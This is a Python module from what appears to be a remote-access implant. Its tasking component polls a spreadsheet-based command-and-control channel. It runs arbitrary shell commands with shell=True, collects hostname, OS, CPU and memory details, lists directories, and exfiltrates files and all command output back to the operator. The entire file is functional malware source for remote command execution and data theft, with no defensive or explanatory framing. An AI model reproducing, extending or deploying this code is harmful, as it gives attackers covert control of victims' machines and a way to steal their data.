"""
Agent tasking module - receives and executes commands from C2
"""
import os
import subprocess
from pathlib import Path
import sys
sys.path.append(str(Path(__file__).parent.parent))

from common.config import AGENT_CREDENTIALS, DATA_TYPES
from common.utils import get_timestamp
from common.sheet_manager import AgentSheetManager


class AgentTasking:
    """Handles command execution and task management"""

    def __init__(self, agent_sheet_id: str, exfiltrator):
        self.agent_sheet_id = agent_sheet_id
        self.sheet_manager = AgentSheetManager(AGENT_CREDENTIALS, agent_sheet_id)
        self.exfiltrator = exfiltrator

    def poll_tasks(self) -> list:
        """Poll for pending tasks from C2"""
        try:
            pending_tasks = self.sheet_manager.get_pending_tasks()
            return pending_tasks
        except Exception as e:
            print(f"[!] Error polling tasks: {e}")
            return []

    def execute_task(self, task: dict):
        """Execute a task and report result"""
        task_id = task.get('Task_ID')
        command = task.get('Command')
        args = task.get('Args', '')

        print(f"[*] Executing task: {task_id}")
        print(f"    Command: {command}")
        print(f"    Args: {args}")

        # Update status to running
        self.sheet_manager.update_task_status(
            task_id,
            'running',
            get_timestamp()
        )

        try:
            # Execute command
            result_session_id = None

            if command == 'download':
                # Exfiltrate file
                result_session_id = self.cmd_download(args)

            elif command == 'shell':
                # Execute shell command
                result_session_id = self.cmd_shell(args)

            elif command == 'sysinfo':
                # Gather system information
                result_session_id = self.cmd_sysinfo()

            elif command == 'ls' or command == 'dir':
                # List directory
                result_session_id = self.cmd_list_directory(args)

            elif command == 'pwd':
                # Print working directory
                result_session_id = self.cmd_pwd()

            else:
                raise ValueError(f"Unknown command: {command}")

            # Update status to completed
            self.sheet_manager.update_task_status(
                task_id,
                'completed',
                get_timestamp(),
                result_session_id or 'success'
            )

            print(f"[+] Task completed: {task_id}")

        except Exception as e:
            print(f"[!] Task failed: {e}")
            self.sheet_manager.update_task_status(
                task_id,
                'failed',
                get_timestamp(),
                str(e)
            )

    def cmd_download(self, file_path: str) -> str:
        """Download (exfiltrate) a file"""
        if not os.path.exists(file_path):
            raise FileNotFoundError(f"File not found: {file_path}")

        session_id = self.exfiltrator.exfiltrate_file(file_path)
        return session_id

    def cmd_shell(self, command: str) -> str:
        """Execute shell command and exfiltrate output"""
        try:
            result = subprocess.run(
                command,
                shell=True,
                capture_output=True,
                text=True,
                timeout=60
            )

            output = f"=== Command: {command} ===\n"
            output += f"Exit Code: {result.returncode}\n\n"
            output += "=== STDOUT ===\n"
            output += result.stdout
            output += "\n=== STDERR ===\n"
            output += result.stderr

            session_id = self.exfiltrator.exfiltrate_text(
                output,
                data_type=DATA_TYPES['COMMAND_OUTPUT']
            )
            return session_id

        except subprocess.TimeoutExpired:
            raise Exception("Command timeout (60s)")

    def cmd_sysinfo(self) -> str:
        """Gather and exfiltrate system information"""
        import platform
        import socket

        info = []
        info.append("=== SYSTEM INFORMATION ===\n")
        info.append(f"Hostname: {socket.gethostname()}")
        info.append(f"System: {platform.system()}")
        info.append(f"Release: {platform.release()}")
        info.append(f"Version: {platform.version()}")
        info.append(f"Machine: {platform.machine()}")
        info.append(f"Processor: {platform.processor()}")
        info.append(f"Python: {platform.python_version()}")

        try:
            import psutil
            info.append(f"\nCPU Count: {psutil.cpu_count()}")
            info.append(f"CPU Usage: {psutil.cpu_percent()}%")
            mem = psutil.virtual_memory()
            info.append(f"Memory Total: {mem.total / (1024**3):.2f} GB")
            info.append(f"Memory Available: {mem.available / (1024**3):.2f} GB")
            info.append(f"Memory Used: {mem.percent}%")
        except ImportError:
            info.append("\npsutil not available - limited system info")

        output = "\n".join(info)
        session_id = self.exfiltrator.exfiltrate_text(
            output,
            data_type=DATA_TYPES['COMMAND_OUTPUT']
        )
        return session_id

    def cmd_list_directory(self, path: str = '.') -> str:
        """List directory contents"""
        if not path:
            path = '.'

        if not os.path.exists(path):
            raise FileNotFoundError(f"Path not found: {path}")

        output = [f"=== Directory Listing: {os.path.abspath(path)} ===\n"]

        try:
            entries = os.listdir(path)
            for entry in sorted(entries):
                full_path = os.path.join(path, entry)
                if os.path.isdir(full_path):
                    output.append(f"[DIR]  {entry}")
                else:
                    size = os.path.getsize(full_path)
                    output.append(f"[FILE] {entry} ({size} bytes)")
        except PermissionError:
            output.append(f"Permission denied: {path}")

        result = "\n".join(output)
        session_id = self.exfiltrator.exfiltrate_text(
            result,
            data_type=DATA_TYPES['COMMAND_OUTPUT']
        )
        return session_id

    def cmd_pwd(self) -> str:
        """Get current working directory"""
        cwd = os.getcwd()
        session_id = self.exfiltrator.exfiltrate_text(
            f"Current Directory: {cwd}",
            data_type=DATA_TYPES['COMMAND_OUTPUT']
        )
        return session_id
